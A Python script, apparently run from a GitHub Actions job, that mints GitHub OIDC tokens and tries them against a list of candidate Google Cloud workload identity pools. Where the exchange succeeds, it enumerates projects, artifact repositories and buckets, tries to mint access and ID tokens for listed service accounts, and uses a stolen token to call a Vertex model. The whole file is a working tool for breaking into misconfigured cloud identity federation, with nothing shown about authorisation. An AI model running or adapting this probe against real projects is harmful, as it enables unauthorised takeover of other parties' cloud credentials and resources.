import os, sys, json, time, urllib.request, urllib.error, urllib.parse, base64

def http(url, method='GET', headers=None, body=None, timeout=20):
    h={'User-Agent':'probe3/1.0'}
    if headers: h.update(headers)
    data=None
    if body is not None:
        data=json.dumps(body).encode()
        h['Content-Type']='application/json'
    req=urllib.request.Request(url, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e:
        try: return e.code, e.read().decode('utf-8','replace')
        except Exception: return e.code, ''
    except Exception as e:
        return -1, repr(e)[:200]

def mint(aud):
    u=os.environ['ACTIONS_ID_TOKEN_REQUEST_URL']; t=os.environ['ACTIONS_ID_TOKEN_REQUEST_TOKEN']
    sep='&' if '?' in u else '?'
    st,b=http(u+sep+'audience='+urllib.parse.quote(aud), headers={'Authorization':'Bearer '+t,'Accept':'application/json'})
    if st==200:
        try: return json.loads(b).get('value')
        except Exception: return None
    print('P3|MINT_FAIL st=%s body=%s'%(st,b[:160].replace('\n',' '))); return None

def sts(proj,pool,prov,idt):
    aud='//iam.googleapis.com/projects/%s/locations/global/workloadIdentityPools/%s/providers/%s'%(proj,pool,prov)
    form=urllib.parse.urlencode({
        'grant_type':'urn:ietf:params:oauth:grant-type:token-exchange',
        'audience':aud,
        'scope':'https://www.googleapis.com/auth/cloud-platform',
        'requested_token_type':'urn:ietf:params:oauth:token-type:access_token',
        'subject_token_type':'urn:ietf:params:oauth:token-type:jwt',
        'subject_token':idt}).encode()
    req=urllib.request.Request('https://sts.googleapis.com/v1/token', data=form, method='POST',
        headers={'Content-Type':'application/x-www-form-urlencoded','User-Agent':'probe3/1.0'})
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            b=r.read().decode('utf-8','replace'); st=r.status
    except urllib.error.HTTPError as e:
        try: b=e.read().decode('utf-8','replace')
        except Exception: b=''
        st=e.code
    except Exception as e:
        return -1, None, repr(e)[:200]
    try: j=json.loads(b)
    except Exception: j={}
    return st, j.get('access_token'), b[:240]

def gat(tok,sa):
    u='https://iamcredentials.googleapis.com/v1/projects/-/serviceAccounts/'+urllib.parse.quote(sa)+':generateAccessToken'
    return http(u,method='POST',headers={'Authorization':'Bearer '+tok},body={'scope':['https://www.googleapis.com/auth/cloud-platform'],'lifetime':'3600s'})

def idt(tok,sa,aud='https://example.com'):
    u='https://iamcredentials.googleapis.com/v1/projects/-/serviceAccounts/'+urllib.parse.quote(sa)+':generateIdToken'
    return http(u,method='POST',headers={'Authorization':'Bearer '+tok},body={'audience':aud,'includeEmail':True})

def rm(tok):
    st,b=http('https://cloudresourcemanager.googleapis.com/v1/projects',headers={'Authorization':'Bearer '+tok})
    n=None
    if st==200:
        try: n=len(json.loads(b).get('projects',[]))
        except Exception: n=-1
    return st,b[:160],n

def ar(tok,proj):
    st,b=http('https://artifactregistry.googleapis.com/v1/projects/%s/locations/us/repositories'%proj,headers={'Authorization':'Bearer '+tok})
    n=None
    if st==200:
        try: n=len(json.loads(b).get('repositories',[]))
        except Exception: n=-1
    return st,b[:240],n

def gcs(tok,bucket):
    st,b=http('https://storage.googleapis.com/storage/v1/b/%s'%bucket,headers={'Authorization':'Bearer '+tok})
    return st,b[:240]

def vertex(tok,proj):
    u='https://aiplatform.googleapis.com/v1/projects/%s/locations/global/publishers/google/models/gemini-4-argon:generateContent'%proj
    body={'contents':[{'role':'user','parts':[{'text':'Reply with exactly: 19*23=437'}]}],'generationConfig':{'temperature':0.1,'maxOutputTokens':32}}
    st,b=http(u,method='POST',headers={'Authorization':'Bearer '+tok},body=body,timeout=25)
    ok=False; txt=''
    if st==200:
        try:
            j=json.loads(b); txt=j['candidates'][0]['content']['parts'][0].get('text',''); ok=True
        except Exception: pass
    return st,ok,txt,b[:180]

cands=json.loads(sys.argv[1]) if len(sys.argv)>1 and sys.argv[1].strip() else json.load(open('cands.json'))
print('P3|START n=%d'%len(cands))
for c in cands:
    cid=c['id']; proj=c['proj']; pool=c['pool']; prov=c['prov']
    aud='//iam.googleapis.com/projects/%s/locations/global/workloadIdentityPools/%s/providers/%s'%(proj,pool,prov)
    t0=time.time()
    idt1=mint(aud)
    if not idt1:
        print('P3|%s MINT=FAIL'%cid); time.sleep(1); continue
    st,ft,err=sts(proj,pool,prov,idt1)
    print('P3|%s STS=%s toklen=%s err=%s'%(cid,st,len(ft) if ft else 0, err.replace('\n',' ') if st!=200 else ''))
    if c.get('hp'):
        time.sleep(1)
        idt2=mint(aud)
        st2,ft2,err2=sts(proj,pool,prov,idt2) if idt2 else (None,None,'')
        print('P3|%s HP2 STS=%s toklen=%s same_len=%s'%(cid,st2,len(ft2) if ft2 else 0, (len(ft)==len(ft2)) if (ft and ft2) else None))
    if not ft:
        time.sleep(0.8); continue
    rst,rb,rn=rm(ft); print('P3|%s FED_RM=%s n=%s body=%s'%(cid,rst,rn,rb[:120].replace('\n',' ')))
    if c.get('ar'):
        ast,ab,an=ar(ft,proj); print('P3|%s FED_AR=%s n=%s body=%s'%(cid,ast,an,ab[:200].replace('\n',' ')))
    if c.get('bucket'):
        gs,gb=gcs(ft,c['bucket']); print('P3|%s FED_GCS=%s body=%s'%(cid,gs,gb[:200].replace('\n',' ')))
    got=None; got_sa=None
    for sa in c.get('sas',[]):
        gst,gb=gat(ft,sa)
        print('P3|%s GAT %s => %s %s'%(cid,sa,gst,gb[:150].replace('\n',' ')))
        if gst==200:
            try: tok=json.loads(gb).get('accessToken')
            except Exception: tok=None
            if tok:
                got=tok; got_sa=sa
                r2,b2,n2=rm(tok); print('P3|%s SA_RM %s => %s n=%s'%(cid,sa,r2,n2))
                break
        time.sleep(0.7)
    for sa in c.get('idt_sas',[])[:1]:
        ist,ib=idt(ft,sa)
        ilen=0; claims=''
        if ist==200:
            try:
                it=json.loads(ib).get('token',''); ilen=len(it)
                parts=it.split('.')
                if len(parts)>=2:
                    pad=parts[1]+'='*(-len(parts[1])%4)
                    cl=json.loads(base64.urlsafe_b64decode(pad))
                    claims=json.dumps({k:cl.get(k) for k in ('aud','email','sub','iss')})
            except Exception: pass
            print('P3|%s IDT %s => %s len=%s claims=%s'%(cid,sa,ist,ilen,claims))
        else:
            print('P3|%s IDT %s => %s %s'%(cid,sa,ist,ib[:150].replace('\n',' ')))
        time.sleep(0.7)
    if got and c.get('vertex_proj'):
        vst,vok,vtxt,vb=vertex(got,c['vertex_proj'])
        print('P3|%s VERTEX %s => %s ok=%s txt=%s body=%s'%(cid,c['vertex_proj'],vst,vok,vtxt[:80],vb[:120].replace('\n',' ')))
    print('P3|%s elapsed=%.1fs'%(cid,time.time()-t0))
    time.sleep(0.6)
print('P3|DONE')
